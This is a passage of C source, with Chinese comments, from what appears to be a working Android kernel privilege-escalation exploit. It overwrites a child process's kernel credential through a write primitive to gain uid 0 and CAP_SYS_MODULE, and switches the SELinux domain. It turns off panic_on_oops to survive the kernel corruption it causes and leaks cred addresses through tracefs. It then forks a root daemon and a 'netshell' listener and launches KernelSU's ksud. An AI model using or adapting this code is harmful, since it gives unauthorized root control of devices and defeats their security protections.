                 * 新对象 —— 这是 capget 第一次能读到落袋掩码的时刻，settle
                 * 之前它永远读的是 real_cred 那份零 cap。被 SELinux 拒也
                 * 没关系，下面还有 prctl 这条不过 LSM 的退路。 */
                if (rc == 0 && syscall(SYS_capget, &h2, d2) == 0)
                    after = (unsigned long long)d2[0].effective |
                            ((unsigned long long)d2[1].effective << 32);
                bset = prctl(PR_CAPBSET_READ, CAP_SYS_MODULE_NUM, 0, 0, 0) > 0;

                /* 身份字段可能还是换页前真 cred 的 uid=2000，或假页父槽写
                 * 留下的内核地址垃圾 —— E3 主流程已不拿它当 settle 门槛，
                 * 这里负责校正成 0。setresgid/setresuid 走内核正规路径
                 * （非 0→0 不会清 cap）；顺序先 gid 后 uid。校正后再确认
                 * 一次 cap 没被 setresuid 意外丢掉。
                 *
                 * 只在校正**确实需要**时才发 syscall（11-29 09:14 之后的
                 * 改动）：这两个调用各自要走一遍
                 *   prepare_creds -> security_task_set*id -> commit_creds
                 * 也就是每发一次就多分配一个 cred_jar 对象、多排一个 RCU
                 * 回调。uid/euid/suid/fsuid 在 pattern 里本来就都写 0，
                 * setresuid(0,0,0) 进内核后四个值全相等，直接 goto out ->
                 * abort_creds()：分配一个马上丢掉，纯粹给 cred_jar 和
                 * RCU 添一遍垃圾。先 getres* 探一遍，已经是 0 就跳过，
                 * 回执里 fix 记 0（含义是"现在就是 0"，不再区分"改的"还是
                 * "本来就对"）。 */
                int fix_gid = -1, fix_uid = -1, ctx_rc = 0;
                if (rc == 0 && (after || bset)) {
                    uint32_t rg = ~0u, eg = ~0u, sgg = ~0u;
                    uint32_t ru = ~0u, eu = ~0u, suu = ~0u;
                    if (syscall(SYS_getresgid, &rg, &eg, &sgg) < 0)
                        rg = eg = sgg = ~0u;
                    if (rg || eg || sgg)
                        fix_gid = (int)syscall(SYS_setresgid, 0, 0, 0);
                    else
                        fix_gid = 0;
                    if (syscall(SYS_getresuid, &ru, &eu, &suu) < 0)
                        ru = eu = suu = ~0u;
                    if (ru || eu || suu)
                        fix_uid = (int)syscall(SYS_setresuid, 0, 0, 0);
                    else
                        fix_uid = 0;
                    if (syscall(SYS_capget, &h2, d2) == 0)
                        after = (unsigned long long)d2[0].effective |
                                ((unsigned long long)d2[1].effective << 32);
                    bset = prctl(PR_CAPBSET_READ, CAP_SYS_MODULE_NUM, 0, 0, 0) > 0;
                }
                /* 域校正：见 selinux_set_current() 上的说明。这条路径是无条件
                 * 尝试 —— settle 子进程接下来就是 rootd / 管理器 / netshell
                 * 的父进程，必须在 fork 之前切好，后代才会继承。失败不影响
                 * 已经拿到的 uid/cap，只是管理器仍注册不上 binder 服务。 */
                {
                    char ctx_before[48] = "", ctx_after[48] = "";
                    (void)proc_attr_current(ctx_before, sizeof(ctx_before));
                    ctx_rc = selinux_set_current("u:r:shell:s0");
                    (void)proc_attr_current(ctx_after, sizeof(ctx_after));
                    if (ctx_rc == 0)
                        STAGE_LOG_V1("SELinux 域 %s -> %s（后代继承，管理器才注册得上服务）",
                                     ctx_before[0] ? ctx_before : "?",
                                     ctx_after[0] ? ctx_after : "?");
                    else
                        STAGE_LOG("SELinux 域切换失败 rc=%d（%s -> %s）：管理器可能"
                                  "仍显示未运行；permissive 下不应失败",
                                  ctx_rc,
                                  ctx_before[0] ? ctx_before : "?",
                                  ctx_after[0] ? ctx_after : "?");
                }
                snprintf(ack, sizeof(ack),
                         "settled rc=%ld errno=%d uid=%u gid=%u CapEff=%#llx"
                         " bset=%d fix=%d,%d pid=%d ctx=%d\n",
                         rc, saved, (unsigned)getuid(), (unsigned)getgid(),
                         after, bset, fix_gid, fix_uid, (int)getpid(), ctx_rc);
            }
            {
                ssize_t w = write(g_report[1], ack, strlen(ack));
                (void)w;
            }
            STAGE_LOG_V1("%s", ack);
            /* 落袋成功，此刻进程持有的才是 cred_jar 正规对象，可以安全
             * fork 出 rootd（它继承落袋后的 uid=0 cred）。判据：CapEff 或
             * bset 任一含 CAP_SYS_MODULE —— capget 可能被 LSM 拒，bset 不会。 */
            if (rc == 0 && ((after & CAP_SYS_MODULE_BIT) || bset) &&
                !g_rootd_forked) {
                pid_t rd = fork();
                if (rd == 0) { setpgid(0, 0); run_rootd(); _exit(0); }
                g_rootd_forked = 1;
                STAGE_LOG("落袋后 fork rootd pid=%d", (int)rd);
            }
            continue;
        }
        if (go == CRED_SYSCTL_CMD) {
            /* 位掩码：1=panic_on_oops 8=panic_timeout。只有 E1 成功
             * （本进程 uid=0）才写得动，否则各位全亮。
             * E3 一旦把 rbtree 写坏就会 oops，这两个开关是保命的。 */
            int rc = 0, v[2] = { -1, -1 };
            char ack[128];
            if (pat_write("/proc/sys/kernel/panic_on_oops", "0\n")) rc |= 1;
            /* 写原语清 panic_on_oops 时已经把相邻的 panic_timeout 一起清 0。
             * 0 是「panic 后不重启」，这里要把它设回来，系统才会自己起来。 */
            if (g_panic_timeout > 0) {
                char pt[16];
                snprintf(pt, sizeof(pt), "%d\n", g_panic_timeout);
                if (pat_write("/proc/sys/kernel/panic", pt)) rc |= 8;
            }
            /* 回读：写成功不等于写成。uid=0 之后这两个文件很可能本来就能读，
             * 之前主进程读成 -1 只是没有权限，不是文件不存在。 */
            (void)sysctl_read_int("/proc/sys/kernel/panic_on_oops", &v[0]);
            (void)sysctl_read_int("/proc/sys/kernel/panic", &v[1]);
            snprintf(ack, sizeof(ack), "sysctl rc=%d uid=%u rb=%d pt=%d\n",
                     rc, getuid(), v[0], v[1]);
            {
                ssize_t w = write(g_report[1], ack, strlen(ack));
                (void)w;
            }
            continue;
        }
        snprintf(msg, sizeof(msg), "uid=%u euid=%u gid=%u egid=%u\n",
                 getuid(), geteuid(), getgid(), getegid());
        {
            ssize_t w = write(g_report[1], msg, strlen(msg));
            (void)w;
        }
        STAGE_LOG("%s", msg);
        /* root 确认后，把 rootd 放到独立进程里：它继承的是 prepare_creds()
         * 复制出来的正规 cred_jar 对象，可以正常 fork/exec/退出。 */
        if (getuid() == 0 && geteuid() == 0 && !g_rootd_forked) {
            pid_t rd = fork();
            if (rd == 0) { setpgid(0, 0); run_rootd(); _exit(0); }
            g_rootd_forked = 1;
            STAGE_LOG("已 fork rootd pid=%d", (int)rd);
        }
    }
}

/* cred_child 是不是真的没了。
 *
 * 不能用 `kill(pid, 0) != 0` 判死：settle 之后 cred_child 的 real_cred 是
 * uid=0，而主进程还是 uid=2000、也没有 CAP_KILL，signal.c 的
 * check_kill_permission() 里 kill_ok_by_cred() 四个 uid_eq 全假，于是
 * sig=0 走进 default 分支返回 -EPERM —— 这是「活着但没权限」，不是死亡。
 * 旧代码把 EPERM 也当成「已不在」，导致 netshell / ksu 两条链
 * 在 settle 成功后全部被这一行拦下，日志还打出「cred_child 已不在」的假象。
 * 只有 ESRCH 才代表进程真的没了。 */
static int cred_child_gone(void)
{
    if (g_cred_child_pid <= 0) return 1;
    if (kill(g_cred_child_pid, 0) == 0) return 0;
    return errno == ESRCH;
}

/* 经 g_wake 让 cred_child(uid=0) fork 出 netshell 监听进程。
 * 经 g_wake 交给 cred_child(uid=0)，绕开 rootd 的 AF_UNIX socket。 */
static int spawn_netshell_via_child(void)
{
    char buf[128];
    struct pollfd pfd;
    unsigned char go = CRED_NETSHELL_CMD;
    ssize_t n;
    if (g_wake[1] < 0 || g_report[0] < 0) return -1;
    if (cred_child_gone()) {
        LOG_WARN("[netshell] cred_child(pid=%d) 已不在", (int)g_cred_child_pid);
        return -1;
    }
    fcntl(g_report[0], F_SETFL, O_NONBLOCK);
    while (read(g_report[0], buf, sizeof(buf)) > 0) ;
    fcntl(g_report[0], F_SETFL, 0);
    if (write(g_wake[1], &go, 1) != 1) return -1;
    pfd.fd = g_report[0]; pfd.events = POLLIN;
    if (poll(&pfd, 1, 3000) <= 0) {
        LOG_WARN("[netshell] 等待 cred_child 回执超时");
        return -1;
    }
    n = read(g_report[0], buf, sizeof(buf) - 1);
    if (n > 0) buf[n] = 0;   /* 仅消费回执维持同步，不再打印 netshell forked */
    return 0;
}

/* 经 g_wake 让 cred_child(uid=0 + shell 域) 复制并启动 /data/adb/ksud。
 * 回执里带 copy 失败 errno 或 launched pid，便于日志判读。 */
static int run_ksud_via_child(void)
{
    char buf[192];
    struct pollfd pfd;
    unsigned char go = CRED_KSUD_CMD;
    ssize_t n;
    if (!g_ksud_found) return 0;
    if (g_wake[1] < 0 || g_report[0] < 0) {
        LOG_WARN("[ksud] cred 通道已关闭，无法下发 ksud 启动");
        return -1;
    }
    if (cred_child_gone()) {
        LOG_WARN("[ksud] cred_child(pid=%d) 已不在", (int)g_cred_child_pid);
        return -1;
    }
    fcntl(g_report[0], F_SETFL, O_NONBLOCK);
    while (read(g_report[0], buf, sizeof(buf)) > 0) ;
    fcntl(g_report[0], F_SETFL, 0);
    if (write(g_wake[1], &go, 1) != 1) return -1;
    pfd.fd = g_report[0]; pfd.events = POLLIN;
    if (poll(&pfd, 1, 5000) <= 0) {
        LOG_WARN("[ksud] 等待 cred_child 回执超时");
        return -1;
    }
    n = read(g_report[0], buf, sizeof(buf) - 1);
    if (n > 0) { buf[n] = 0; LOG_INFO("[ksud] 回执：%s", buf); }
    return 0;
}

/* 在 shell 域里跑 lsmod（uid 仍是主进程的 2000，只把 SELinux 域切到
 * u:r:shell:s0），输出里用独立 token 匹配 "kernelsu"：命中返回 1，没有 0，
 * fork/pipe 失败 -1。没有 /system/bin/lsmod 时回退直接读 /proc/modules
 * （格式与 lsmod 相同）。这就是判断 ksud late-load 是否成功的依据。 */
static int shell_lsmod_has_kernelsu(void)
{
    int pfd[2], hit = 0;
    pid_t p;
    static char out[32768];
    size_t used = 0;

    if (pipe(pfd) != 0) return -1;
    p = fork();
    if (p < 0) { close(pfd[0]); close(pfd[1]); return -1; }
    if (p == 0) {
        int fd;
        char *av[] = { (char *)"lsmod", NULL };
        dup2(pfd[1], STDOUT_FILENO);
        dup2(pfd[1], STDERR_FILENO);
        close(pfd[0]); close(pfd[1]);
        /* /proc/self/attr/exec 只影响本次 exec 的域 */
        fd = open("/proc/self/attr/exec", O_WRONLY | O_CLOEXEC);
        if (fd >= 0) {
            ssize_t iw = write(fd, "u:r:shell:s0", 12);
            (void)iw;
            close(fd);
        }
        execv("/system/bin/lsmod", av);
        /* 没有 lsmod 就直接把 /proc/modules 打到 stdout，格式一致 */
        fd = open("/proc/modules", O_RDONLY | O_CLOEXEC);
        if (fd >= 0) {
            char b[4096];
            ssize_t n;
            while ((n = read(fd, b, sizeof(b))) > 0) {
                ssize_t off = 0;
                while (off < n) {
                    ssize_t w = write(STDOUT_FILENO, b + off, (size_t)(n - off));
                    if (w <= 0) break;
                    off += w;
                }
            }
        }
        _exit(127);
    }
    close(pfd[1]);
    /* lsmod 输出远小于 32KB；读到 EOF 或超时（防子进程卡死）为止 */
    for (;;) {
        struct pollfd pf = { .fd = pfd[0], .events = POLLIN };
        int pr = poll(&pf, 1, 3000);
        if (pr <= 0) break;
        if (used >= sizeof(out) - 1) break;
        {
            ssize_t n = read(pfd[0], out + used, sizeof(out) - 1 - used);
            if (n <= 0) break;
            used += (size_t)n;
        }
    }
    close(pfd[0]);
    {
        int st = 0;
        waitpid(p, &st, 0);
    }
    out[used] = 0;
    /* 独立 token 匹配：前后必须是行首/空白/行尾，避免撞到别的模块名 */
    {
        const char *tok = "kernelsu";
        size_t tl = strlen(tok);
        const char *q = out;
        while ((q = strstr(q, tok)) != NULL) {
            unsigned char before = (q == out) ? '\n' : (unsigned char)q[-1];
            unsigned char after = (unsigned char)q[tl];
            int bok = (before == ' ' || before == '\t' ||
                       before == '\n' || before == '\r');
            int aok = (after == 0 || after == ' ' || after == '\t' ||
                       after == '\n' || after == '\r');
            if (bok && aok) { hit = 1; break; }
            q += tl;
        }
    }
    return hit;
}

/* 轮询等 ksud late-load 把 kernelsu 模块挂上：每 200ms 查一次 lsmod，超时 0。 */
static int wait_kernelsu_module(int timeout_ms)
{
    int waited = 0;
    for (;;) {
        if (shell_lsmod_has_kernelsu() == 1) return 1;
        if (waited >= timeout_ms) return 0;
        usleep(200 * 1000);
        waited += 200;
    }
}

/*
 * 让 cred_child 执行一次 capset 并等回执。tracing_on 由调用方控制，
 * 分配必须落在「已开 trace」到「关 trace」之间。
 */
/*
 * --cred-only 没有 stage_c，得自己把 capset 触发子进程拉起来。
 * stage_c 里那套 fork 保持原样：它同时还要用这次 fork 产生的
 * task_struct 分配做 leak_task，两件事不能合并。
 */
static int cred_child_ensure(void)
{
    if (g_cred_child_pid > 0) return 0;
    if (pipe(g_wake) || pipe(g_report)) {
        STAGE_LOG("pipe 失败 errno=%d", errno);
        return -1;
    }
    g_cred_child_pid = fork();
    if (g_cred_child_pid == 0) cred_child();
    if (g_cred_child_pid < 0) {
        STAGE_LOG("fork 失败 errno=%d", errno);
        return -1;
    }
    close(g_wake[0]); g_wake[0] = -1;
    close(g_report[1]); g_report[1] = -1;
    /* 等子进程进 mlockall 和读循环，否则第一次 capset 可能赶在它启动前 */
    {
        struct timespec nap = { .tv_sec = 0, .tv_nsec = 50000000L };
        nanosleep(&nap, NULL);
    }
    return 0;
}

/* 仅探测模式不留常驻进程，取完值就把触发子进程收掉 */
static void cred_child_reap(void)
{
    if (g_cred_child_pid > 0) {
        kill(g_cred_child_pid, SIGKILL);
        (void)waitpid(g_cred_child_pid, NULL, 0);
        g_cred_child_pid = -1;
    }
    if (g_wake[1] >= 0)   { close(g_wake[1]);   g_wake[1] = -1; }
    if (g_wake[0] >= 0)   { close(g_wake[0]);   g_wake[0] = -1; }
    if (g_report[0] >= 0) { close(g_report[0]); g_report[0] = -1; }
    if (g_report[1] >= 0) { close(g_report[1]); g_report[1] = -1; }
}

static int cred_child_capset(void)
{
    unsigned char cmd = CRED_CAPSET_CMD;
    char buf[64];
    struct pollfd pfd;
    ssize_t n;
    if (g_wake[1] < 0 || g_report[0] < 0) return -1;
    fcntl(g_report[0], F_SETFL, O_NONBLOCK);
    while (read(g_report[0], buf, sizeof(buf)) > 0) ;
    fcntl(g_report[0], F_SETFL, 0);
    if (write(g_wake[1], &cmd, 1) != 1) return -1;
    pfd.fd = g_report[0]; pfd.events = POLLIN;
    if (poll(&pfd, 1, 3000) <= 0) { STAGE_LOG("capset 无应答"); return -1; }
    n = read(g_report[0], buf, sizeof(buf) - 1);
    if (n <= 0) return -1;
    buf[n] = 0;
    STAGE_LOG("%s", buf);
    return 0;
}

/* 问 cred_child 自己现在的 uid/euid（命令字 0xC0，只回一行，不带副作用）。
 *
 * E1 的判定必须用它：capset 是在子进程里跑的，prepare_creds() 分配的新 cred
 * 归子进程，写 cred+4 改的也是子进程 —— 主进程仍持 fork 时共享的旧 cred，
 * 它的 getuid() 永远还是 2000。 */
static int cred_child_uid(uint32_t *uid, uint32_t *euid)
{
    unsigned char cmd = CRED_UID_CMD;
    char buf[96];
    struct pollfd pfd;
    ssize_t n;

    *uid = *euid = ~0u;
    if (g_wake[1] < 0 || g_report[0] < 0) return -1;
    fcntl(g_report[0], F_SETFL, O_NONBLOCK);
    while (read(g_report[0], buf, sizeof(buf)) > 0) ;
    fcntl(g_report[0], F_SETFL, 0);
    if (write(g_wake[1], &cmd, 1) != 1) return -1;
    pfd.fd = g_report[0]; pfd.events = POLLIN;
    if (poll(&pfd, 1, 3000) <= 0) { STAGE_LOG("cred_child 无应答（uid 询问）"); return -1; }
    n = read(g_report[0], buf, sizeof(buf) - 1);
    if (n <= 0) return -1;
    buf[n] = 0;
    if (sscanf(buf, "uid=%u euid=%u", uid, euid) != 2) {
        STAGE_LOG("cred_child 回执无法解析: %.60s", buf);
        return -1;
    }
    return 0;
}

/* 问 cred_child 它的 uid/gid/euid/CapEff。
 *
 * 这是 E3 唯一正确的判据：写原语改的是 cred_child->cred（g_task 来自
 * copy_process 的 dup_task_struct），主进程的 cred 一个字节都没动。 */
static int cred_child_status(uint32_t *uid, uint32_t *gid, uint32_t *euid,
                             uint64_t *caps, int *bset)
{
    unsigned char cmd = CRED_STATUS_CMD;
    char buf[768];   /* tail 带 poll= + bset= + self= 字段，需容纳更长的回执 */
    struct pollfd pfd;
    ssize_t n;
    uint32_t u = 0, g = 0, e = 0;
    unsigned long long c = 0;
    long rc = 0;
    int er = 0;

    g_capget_errno = 0;
    *uid = *gid = *euid = ~0u;
    *caps = 0;
    if (bset) *bset = 0;
    if (g_wake[1] < 0 || g_report[0] < 0) return -1;
    fcntl(g_report[0], F_SETFL, O_NONBLOCK);
    while (read(g_report[0], buf, sizeof(buf)) > 0) ;
    fcntl(g_report[0], F_SETFL, 0);
    if (write(g_wake[1], &cmd, 1) != 1) return -1;
    pfd.fd = g_report[0]; pfd.events = POLLIN;
    if (poll(&pfd, 1, 3000) <= 0) {
        STAGE_LOG("cred_child 无应答（status 询问）");
        return -1;
    }
    n = read(g_report[0], buf, sizeof(buf) - 1);
    if (n <= 0) return -1;
    buf[n] = 0;
    if (sscanf(buf, "status rc=%ld errno=%d uid=%u gid=%u euid=%u CapEff=%llx",
               &rc, &er, &u, &g, &e, &c) != 6) {
        STAGE_LOG("status 回执无法解析: %.80s", buf);
        return -1;
    }
    /* 判据采样字段 atom= + poll=：cred_child 在带 deadline 的轮询里取，
     * 与主字段 uid/gid/euid/CapEff 来自同一份 cred。poll_ok 才是「plant
     * 成功」的判据。老版本回执没有这两段，则回退用主字段、不做诊断。 */
    memset(&g_atomic_cred, 0, sizeof(g_atomic_cred));
    {
        char *ap = strstr(buf, " atom=");
        if (ap) {
            unsigned au0, au1, au2, au3, ag0, ag1, ag2, ag3;
            if (sscanf(ap + 6, "%u,%u,%u,%u/%u,%u,%u,%u",
                       &au0, &au1, &au2, &au3,
                       &ag0, &ag1, &ag2, &ag3) == 8) {
                g_atomic_cred.uid[0] = au0; g_atomic_cred.uid[1] = au1;
                g_atomic_cred.uid[2] = au2; g_atomic_cred.uid[3] = au3;
                g_atomic_cred.gid[0] = ag0; g_atomic_cred.gid[1] = ag1;
                g_atomic_cred.gid[2] = ag2; g_atomic_cred.gid[3] = ag3;
                g_atomic_cred.have = 1;
            }
        }
        /* poll=have_res,poll_ok,poll_n,poll_lat */
        {
            char *pp = strstr(buf, " poll=");
            int hr = 0, pk = 0, pn = 0, pl = -1;
            if (pp && sscanf(pp + 6, "%d,%d,%d,%d",
                             &hr, &pk, &pn, &pl) == 4) {
                g_atomic_cred.have_res = hr;
                g_atomic_cred.poll_ok   = pk;
                g_atomic_cred.poll_n    = pn;
                g_atomic_cred.poll_lat  = pl;
            }
        }
        /* bset=prctl(PR_CAPBSET_READ, CAP_SYS_MODULE)：plant 的唯一判据。
         * CapEff 在 settle 之前恒 0（capget 读 real_cred），不能当判据。 */
        {
            char *bp = strstr(buf, " bset=");
            int bsv = 0;
            if (bp && sscanf(bp + 6, "%d", &bsv) == 1 && bset)
                *bset = bsv;
        }
    }
    /* 交叉验证字段：新版本 tail 带 self=，老版本没有也能正常工作。
     * 只解析、只打印，不参与成功/失败判定——判据是 bset（prctl 读
     * current->cred->cap_bset），status 的 Cap* 读的是 real_cred，值恒 0。 */
    memset(&g_self_status, 0, sizeof(g_self_status));
    {
        char *sp = strstr(buf, " self=");
        if (sp) {
            unsigned long long c0 = 0, c1 = 0, c2 = 0, c3 = 0, c4 = 0;
            int gi;
            gi = sscanf(sp + 6,
                        "%d,%d,%d/%u,%u,%u,%u/%u,%u,%u,%u/%llx,%llx,%llx,%llx,%llx",
                        &g_self_status.have_uid, &g_self_status.have_gid,
                        &g_self_status.have_cap,
                        &g_self_status.uid[0], &g_self_status.uid[1],
                        &g_self_status.uid[2], &g_self_status.uid[3],
                        &g_self_status.gid[0], &g_self_status.gid[1],
                        &g_self_status.gid[2], &g_self_status.gid[3],
                        &c0, &c1, &c2, &c3, &c4);
            if (gi == 16) {
                g_self_status.cap[0] = c0; g_self_status.cap[1] = c1;
                g_self_status.cap[2] = c2; g_self_status.cap[3] = c3;
                g_self_status.cap[4] = c4;
            }
        }
        if (g_self_status.have_uid || g_self_status.have_cap) {
            STAGE_LOG_V1("status 文件交叉验证（cred_child 自读 /proc/self/status，"
                         "不过 SELinux avc）：uid=%u/%u/%u/%u gid=%u/%u/%u/%u "
                         "inh=%#" PRIx64 " prm=%#" PRIx64 " eff=%#" PRIx64
                         " bnd=%#" PRIx64 " amb=%#" PRIx64
                         "（have=%d/%d/%d，saved uid=%u sgid=%u）",
                      (unsigned)g_self_status.uid[0], (unsigned)g_self_status.uid[1],
                      (unsigned)g_self_status.uid[2], (unsigned)g_self_status.uid[3],
                      (unsigned)g_self_status.gid[0], (unsigned)g_self_status.gid[1],
                      (unsigned)g_self_status.gid[2], (unsigned)g_self_status.gid[3],
                      g_self_status.cap[0], g_self_status.cap[1],
                      g_self_status.cap[2], g_self_status.cap[3],
                      g_self_status.cap[4],
                      g_self_status.have_uid, g_self_status.have_gid,
                      g_self_status.have_cap,
                      (unsigned)g_self_status.uid[2],
                      (unsigned)g_self_status.gid[2]);
            /* 轮询自诊断：poll_ok = 100ms 窗口内 prctl 报 bset 里有
             * CAP_SYS_MODULE。这是 plant 成功的唯一判据 —— capget 读
             * real_cred、settle 前恒 0，只能等落袋之后再当验收。 */
            if (g_atomic_cred.have) {
                uint32_t sv = g_atomic_cred.uid[2];   /* saved uid@12 */
                if (g_atomic_cred.poll_ok)
                    STAGE_LOG_V1("轮询自诊断：plant 成功——轮询第 %d 次"
                                 "（%dms）读到 bset 含 CAP_SYS_MODULE；"
                                 "uid=%u/%u/%u",
                                 g_atomic_cred.poll_n, g_atomic_cred.poll_lat,
                                 (unsigned)u, (unsigned)e, (unsigned)sv);
                else if (g_atomic_cred.have_res &&
                         (u >= 0xffff0000u || e >= 0xffff0000u ||
                          sv >= 0xffff0000u))
                    STAGE_LOG_V1("轮询自诊断：身份是内核地址高半部、bset 也没有 "
                                 "CAP_SYS_MODULE（uid=%u/%u/%u）——plant 没落到 "
                                 "cred->cap_bset 上，页被覆写或写偏",
                                 (unsigned)u, (unsigned)e, (unsigned)sv);
                else if (g_atomic_cred.have_res && sv != 0 && sv != u)
                    STAGE_LOG_V1("轮询自诊断：E1 残血真 cred（saved uid=%u≠0），"
                                 "plant 未生效", (unsigned)sv);
                else
                    STAGE_LOG_V1("轮询自诊断：身份全零但 bset 不含 CAP_SYS_MODULE"
                                 "（have_res=%d）——页装上了但 cap_bset 那格没写对",
                                 g_atomic_cred.have_res);
            }
        }
    }
    if (rc != 0) {
        g_capget_errno = er;
        STAGE_LOG("cred_child capget 失败 rc=%ld errno=%d（%s）：这是 SELinux "
                  "策略拒绝（kernel 域 process getcap 没放行），不是通道断，"
                  "也不是页坏了", rc, er,
                  er == EACCES ? "EACCES" : er == EPERM ? "EPERM" :
                  er == ESRCH  ? "ESRCH"  : "其他");
        return -2;
    }
    *uid = u; *gid = g; *euid = e; *caps = (uint64_t)c;
    return 0;
}

/* 让 cred_child 把页内假 cred 落袋成 cred_jar 正规对象，再回报落袋后的值。
 * 必须在 fork/exec/netshell 之前调用，否则假 cred 的 usage=0 会被
 * put_cred 减到 0 触发 __put_cred，free 一块 skb 页。 */
static int cred_child_settle(uint32_t *uid, uint32_t *gid, uint64_t *caps,
                             int *bset, int *fix_gid, int *fix_uid)
{
    unsigned char cmd = CRED_SETTLE_CMD;
    char buf[192];
    struct pollfd pfd;
    ssize_t n;
    long rc = -1;
    uint32_t u = 0, g = 0;
    unsigned long long c = 0;
    int bs = 0, fg = -1, fu = -1, np = -1;

    *uid = *gid = ~0u;
    *caps = 0;
    if (bset) *bset = 0;
    if (fix_gid) *fix_gid = -1;
    if (fix_uid) *fix_uid = -1;
    if (g_wake[1] < 0 || g_report[0] < 0) return -1;
    fcntl(g_report[0], F_SETFL, O_NONBLOCK);
    while (read(g_report[0], buf, sizeof(buf)) > 0) ;
    fcntl(g_report[0], F_SETFL, 0);
    if (write(g_wake[1], &cmd, 1) != 1) return -1;
    pfd.fd = g_report[0]; pfd.events = POLLIN;
    if (poll(&pfd, 1, 3000) <= 0) {
        STAGE_LOG("cred_child 无应答（settle）");
        return -1;
    }
    n = read(g_report[0], buf, sizeof(buf) - 1);
    if (n <= 0) return -1;
    buf[n] = 0;
    /* 新回执尾部带 bset=%d fix=gidrc,uidrc。用 <4 而非 ==7：即使
     * bset/fix 段缺失（老版本 cred_child）也能解析基础四字段。 */
    if (sscanf(buf, "settled rc=%ld errno=%*d uid=%u gid=%u CapEff=%llx"
               " bset=%d fix=%d,%d pid=%d",
               &rc, &u, &g, &c, &bs, &fg, &fu, &np) < 4) {
        STAGE_LOG("settle 回执无法解析: %.80s", buf);
        return -1;
    }
    /* settle 由 cred_child fork 出来的子进程兑现（父进程已退出），之后
     * 通道、exec、netshell、ksu 全部转由新 pid 承载。老版本回执没有
     * pid= 段，np 保持 -1，沿用原来的 pid。 */
    if (np > 0 && np != (int)g_cred_child_pid) {
        STAGE_LOG_V1("cred_child 换人：pid %d → %d（settle 子进程接管命令循环）",
                     (int)g_cred_child_pid, np);
        g_cred_child_pid = (pid_t)np;
    }
    if (bset) *bset = bs;
    if (fix_gid) *fix_gid = fg;
    if (fix_uid) *fix_uid = fu;
    *uid = u; *gid = g; *caps = (uint64_t)c;
    return (rc == 0) ? 0 : -1;
}

/* 让 uid=0 的 cred_child 代写两个 sysctl。返回位掩码（1 panic_on_oops /
 * 8 panic_timeout），-1 表示通道不通或回执坏掉。 */
static int cred_child_sysctl(int *rb_panic, int *rb_pt)
{
    unsigned char cmd = CRED_SYSCTL_CMD;
    char buf[128];
    struct pollfd pfd;
    ssize_t n;
    int rc = -1, a = -1, d = -1;

    if (rb_panic) *rb_panic = -1;
    if (rb_pt)    *rb_pt    = -1;
    if (g_wake[1] < 0 || g_report[0] < 0) return -1;
    fcntl(g_report[0], F_SETFL, O_NONBLOCK);
    while (read(g_report[0], buf, sizeof(buf)) > 0) ;
    fcntl(g_report[0], F_SETFL, 0);
    if (write(g_wake[1], &cmd, 1) != 1) return -1;
    pfd.fd = g_report[0]; pfd.events = POLLIN;
    if (poll(&pfd, 1, 3000) <= 0) { STAGE_LOG("cred_child 无应答（sysctl）"); return -1; }
    n = read(g_report[0], buf, sizeof(buf) - 1);
    if (n <= 0) return -1;
    buf[n] = 0;
    if (sscanf(buf, "sysctl rc=%d uid=%*u rb=%d pt=%d", &rc, &a, &d) < 1)
        return -1;
    if (rb_panic) *rb_panic = a;
    if (rb_pt)    *rb_pt    = d;
    return rc;
}

/*
 * 从 cpu0 的文本 trace 里挑出 cred 分配。
 * 首选 call_site 打印成 prepare_creds+0x.. 的行（最准）；退而求其次
 * 按 bytes_req == sizeof(struct cred) 匹配（capset 期间分配很少）。
 */
/* 回读 kmem_cache_alloc 的 enable 状态，语义与 event_state() 一致：
 *   -1 读不到、0 明确关闭、1 hard-enabled、2 由 trigger 借道（"1*"）。
 *
 * 这里绝不能用「open 失败就当关闭」的写法。真机上 trigger 借道之后 enable
 * 文件会变成不可读，事件其实一直在跳 —— 同一轮的 mm_page_alloc 回读也是 -1，
 * 却照样被回填抓住 pfn。把 -1 当关闭，等于自己把能用的轮次判死。 */
static int kmem_event_enabled(void)
{
    return event_state("kmem_cache_alloc");
}

/*
 * 用 tracefs filter 把 kmem_cache_alloc 限制在 cred_child 一个 pid 上。
 *
 * raw 记录是紧凑二进制，逐字节扫描没有可靠的记录边界，读不到
 * trace_entry.pid；而文本 trace 的 ptr 被 %p 哈希成 32 位 ID，取不到 KVA。
 * 两条路都走不通时，唯一干净的办法是让内核在写 ring 之前就丢掉别人的分配。
 *
 * 这一步直接决定 --cred-only 的结果：画像 cred_link 只要和真机 build 的
 * prepare_creds() 不在同一条指令上，by_site 就恒为 0，只能退到
 * bytes_req == cred_size 的弱匹配；而 176 字节的 slab 不止 cred 一家，
 * 弱匹配会把噪声地址当成 cred 交出去。
 */
static int kmem_pid_filter(pid_t pid)
{
    char rule[48];
    int rc;
    g_kmem_filter_ok = 0;
    if (pid <= 0) return -1;
    snprintf(rule, sizeof(rule), "common_pid == %d\n", (int)pid);
    rc = write_file(TRACE "/events/kmem/kmem_cache_alloc/filter", rule);
    if (!rc) g_kmem_filter_ok = 1;
    return rc;
}

static void kmem_pid_filter_clear(void)
{
    write_file(TRACE "/events/kmem/kmem_cache_alloc/filter", "0\n");
    g_kmem_filter_ok = 0;
}

/*
 * 从 cpu0 的二进制 raw trace 取 cred 分配的真实地址。
 *
 * 文本 trace 里的 ptr 会被内核的 %p 哈希成 32 位 ID（真机日志里是
 * ptr=000000009a5111d0），拿不到 KVA；raw 流里存的是原始 8 字节，
 * collect_nth 取 k_itimer 地址走的就是这条路。
 *
 * entry 布局（与 collect_nth 一致）：
 *   +0 call_site, +8 ptr, +16 bytes_req, +24 bytes_alloc
 * 注意 cred 的 bytes_req=176 而 bytes_alloc=192，两者不等，所以这里
 * 必须用 +16；collect_nth 用 +24 是因为 k_itimer 的 264/264 相同。
 *
 * 优先 call_site == slide(cred_link)，退路 bytes_req == cred_size。
 */
/*
 * raw 记录里的 call_site 一定是内核 .text 的地址（slide 后与 timer_link
 * 同段）。逐字节扫描时用它做「记录边界」校验：只有真落在 call_site
 * 字段上的 i 才可能通过，偶然撞上 bytes_req==176 的偏移会被排掉。
 */
static int kernel_text_like(uint64_t v)
{
    uint64_t ref = slide_addr(P.timer_link);
    return (v >> 32) == (ref >> 32) && (v & 3) == 0;
}

static int collect_cred_ptr_raw(uint64_t *out)
{
    uint8_t *buf = raw_buf(8U << 20);
    uint64_t site = slide_addr(P.cred_link);
    size_t used = 0, i;
    int fd, by_site = 0, by_pid = 0, by_any = 0, by_site_pid = 0;
    uint64_t pick = 0, pick_pid = 0, pick_any = 0;
